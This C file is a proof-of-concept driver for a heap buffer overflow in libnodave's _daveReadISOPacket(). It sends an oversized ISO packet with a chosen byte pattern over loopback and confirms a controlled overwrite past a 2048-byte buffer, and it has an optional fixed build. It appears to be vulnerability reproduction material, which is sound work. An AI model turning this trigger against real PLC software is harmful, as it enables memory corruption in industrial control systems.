/* Driver for CVE-2026-138310, libnodave 0.8.5 _daveReadISOPacket().
 * All traffic is generated locally and sent over a 127.0.0.1 TCP connection
 * created by this process. No external host is contacted.
 *
 * The two functions under test are verbatim slices of pinned nodave.c
 * (see fn-vuln.inc); this file only supplies the surrounding types and a
 * local loopback peer. In FIXED builds fn-fixed.inc adds the upstream-style
 * length guard that the bug report suggests; there is no released fix.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <sys/time.h>
#include <netinet/in.h>
#include <arpa/inet.h>

typedef unsigned char uc;
#define daveDebugByte 0x80
#define daveMaxRawLen 2048
#define DECL2

/* Minimal stand-ins for the nodave.h fields the two pinned functions use. */
typedef struct {
    int timeout;
    struct { int rfd; int wfd; } fd;
} daveInterface;

int daveDebug = 0;
#define LOG1(...) ((void)0)
#define LOG2(...) ((void)0)
#define LOG3(...) ((void)0)
void _daveDump(char *s, uc *b, int len)
{
    (void)s; (void)b; (void)len;
}

#ifdef WRAP_ARENA
void *__real_malloc(size_t n);
#else
static void *__real_malloc(size_t n) { return malloc(n); }
#endif
#ifdef WRAP_ARENA
void *__real_malloc(size_t n);
static size_t arena_req;
static size_t arena_alloc;
void *__wrap_malloc(size_t n)
{
    arena_req = n;
    arena_alloc = n + 65536;
    return __real_malloc(arena_alloc);
}
#endif

#ifdef FIXED
#include "fn-fixed.inc"
#else
#include "fn-vuln.inc"
#endif

static int write_all(int fd, const unsigned char *p, int n)
{
    int off = 0;
    while (off < n) {
        int r = (int)write(fd, p + off, (size_t)(n - off));
        if (r <= 0) return -1;
        off += r;
    }
    return 0;
}

int main(int argc, char **argv)
{
    int length = (argc > 1) ? (int)strtol(argv[1], NULL, 0) : 0x2000;
    int pattern = (argc > 2) ? (int)strtol(argv[2], NULL, 0) : 0x41;
    int total, ls, cs, acc, res, i;
    socklen_t sl;
    struct sockaddr_in sa;
    unsigned char *pkt, *buf;
    daveInterface di;

    if (length < 4 || length > 65535) {
        printf("BAD_LENGTH %d\n", length);
        return 2;
    }
    total = length;
    pkt = (unsigned char *)__real_malloc((size_t)total);
    memset(pkt, 0, (size_t)total);
    pkt[0] = 0x03;
    pkt[1] = 0x00;
    pkt[2] = (unsigned char)((length >> 8) & 0xff);
    pkt[3] = (unsigned char)(length & 0xff);
    for (i = 4; i < total; i++)
        pkt[i] = (unsigned char)(pattern + ((i - 4) & 3));

    ls = socket(AF_INET, SOCK_STREAM, 0);
    if (ls < 0) { perror("socket"); return 2; }
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = htons(0);
    sl = sizeof(sa);
    if (bind(ls, (struct sockaddr *)&sa, sizeof(sa)) < 0 ||
        getsockname(ls, (struct sockaddr *)&sa, &sl) < 0 ||
        listen(ls, 1) < 0) { perror("listen"); return 2; }
    cs = socket(AF_INET, SOCK_STREAM, 0);
    if (cs < 0 || connect(cs, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("connect"); return 2;
    }
    acc = accept(ls, NULL, NULL);
    if (acc < 0) { perror("accept"); return 2; }
    if (write_all(cs, pkt, total) < 0) { perror("write"); return 2; }

    memset(&di, 0, sizeof(di));
    di.timeout = 1000000;
    di.fd.rfd = acc;
    di.fd.wfd = cs;

    buf = (unsigned char *)malloc(2048);
    memset(buf, 0, 2048);
    res = _daveReadISOPacket(&di, buf);

    printf("WIRE=127.0.0.1 LEN=%d PATTERN=%#x RES=%d", length, pattern, res);
#ifdef WRAP_ARENA
    {
        int first = -1, wrong = 0, n = 0, off;
        for (off = 2048; off < length && off < 2048 + 65536; off++) {
            unsigned char want = (unsigned char)(pattern + ((off - 4) & 3));
            if (first < 0) first = off;
            if (buf[off] != want) wrong++;
            n++;
        }
        printf(" REQ=%zu ALLOC=%zu OVERFLOW_LEN=%d FIRST_CHOSEN_OFF=%d CHOSEN_BYTES=%d WRONG=%d FIRST=%02x EXPECT=%02x MATCH=%s",
               arena_req, arena_alloc, length - 2048, first, n, wrong,
               first >= 0 ? buf[first] : 0,
               first >= 0 ? (unsigned char)(pattern + ((first - 4) & 3)) : 0,
               (first >= 0 && wrong == 0) ? "YES" : "NO");
    }
#endif
    printf("\n");
    close(acc);
    close(cs);
    close(ls);
    return 0;
}
